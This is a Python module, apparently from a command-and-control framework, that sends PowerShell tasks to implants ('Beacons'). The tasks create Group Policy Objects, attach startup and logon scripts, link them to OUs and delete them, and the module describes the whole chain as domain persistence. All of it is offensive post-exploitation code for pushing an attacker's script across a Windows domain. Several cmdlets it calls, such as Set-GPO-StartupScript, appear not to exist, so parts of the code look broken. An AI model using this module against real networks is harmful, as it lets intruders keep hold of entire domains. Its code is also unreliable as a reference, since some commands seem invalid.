"""
GPO Deploy — Deploy via Group Policy
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class GPODeploy:
    """
    GPO deployment module
    
    Methods:
    - Create GPO
    - Link GPO
    - Deploy scripts via GPO
    - Domain persistence
    """
    
    @staticmethod
    def create_gpo(implant_id: str, name: str, domain: str = "") -> Optional[int]:
        """
        Create a GPO
        
        Args:
            implant_id: Beacon ID
            name: GPO name
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if domain:
            return manager.add_task(
                implant_id,
                f'powershell -command "New-GPO -Name \'{name}\' -Domain {domain}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "New-GPO -Name \'{name}\'"'
            )
    
    @staticmethod
    def link_gpo(implant_id: str, gpo_name: str, target_ou: str, domain: str = "") -> Optional[int]:
        """
        Link GPO to an OU
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            target_ou: Target OU path
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if domain:
            return manager.add_task(
                implant_id,
                f'powershell -command "New-GPLink -Name \'{gpo_name}\' -Target \'{target_ou}\' -Domain {domain}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "New-GPLink -Name \'{gpo_name}\' -Target \'{target_ou}\'"'
            )
    
    @staticmethod
    def add_startup_script(implant_id: str, gpo_name: str, script_path: str) -> Optional[int]:
        """
        Add startup script to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPO-StartupScript -Name \'{gpo_name}\' -Script \'{script_path}\'"'
        )
    
    @staticmethod
    def add_shutdown_script(implant_id: str, gpo_name: str, script_path: str) -> Optional[int]:
        """
        Add shutdown script to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPO-ShutdownScript -Name \'{gpo_name}\' -Script \'{script_path}\'"'
        )
    
    @staticmethod
    def add_logon_script(implant_id: str, gpo_name: str, script_path: str) -> Optional[int]:
        """
        Add logon script to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPO-LogonScript -Name \'{gpo_name}\' -Script \'{script_path}\'"'
        )
    
    @staticmethod
    def create_gpo_with_persistence(implant_id: str, gpo_name: str, script_path: str,
                                    domain: str = "", target_ou: str = "") -> Dict[str, Any]:
        """
        Create GPO with persistence scripts
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            domain: Domain name
            target_ou: Target OU
            
        Returns:
            Status dictionary
        """
        results = {}
        
        # Create GPO
        results["create"] = GPODeploy.create_gpo(implant_id, gpo_name, domain)
        time.sleep(1)
        
        # Add scripts
        results["startup"] = GPODeploy.add_startup_script(implant_id, gpo_name, script_path)
        time.sleep(1)
        results["logon"] = GPODeploy.add_logon_script(implant_id, gpo_name, script_path)
        time.sleep(1)
        
        # Link GPO
        if target_ou:
            results["link"] = GPODeploy.link_gpo(implant_id, gpo_name, target_ou, domain)
        
        return results
    
    @staticmethod
    def list_gpos(implant_id: str, domain: str = "") -> Optional[int]:
        """
        List GPOs in domain
        
        Args:
            implant_id: Beacon ID
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if domain:
            return manager.add_task(
                implant_id,
                f'powershell -command "Get-GPO -Domain {domain}"'
            )
        else:
            return manager.add_task(
                implant_id,
                'powershell -command "Get-GPO"'
            )
    
    @staticmethod
    def remove_gpo(implant_id: str, gpo_name: str, domain: str = "") -> Optional[int]:
        """
        Remove a GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if domain:
            return manager.add_task(
                implant_id,
                f'powershell -command "Remove-GPO -Name \'{gpo_name}\' -Domain {domain} -Force"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "Remove-GPO -Name \'{gpo_name}\' -Force"'
            )
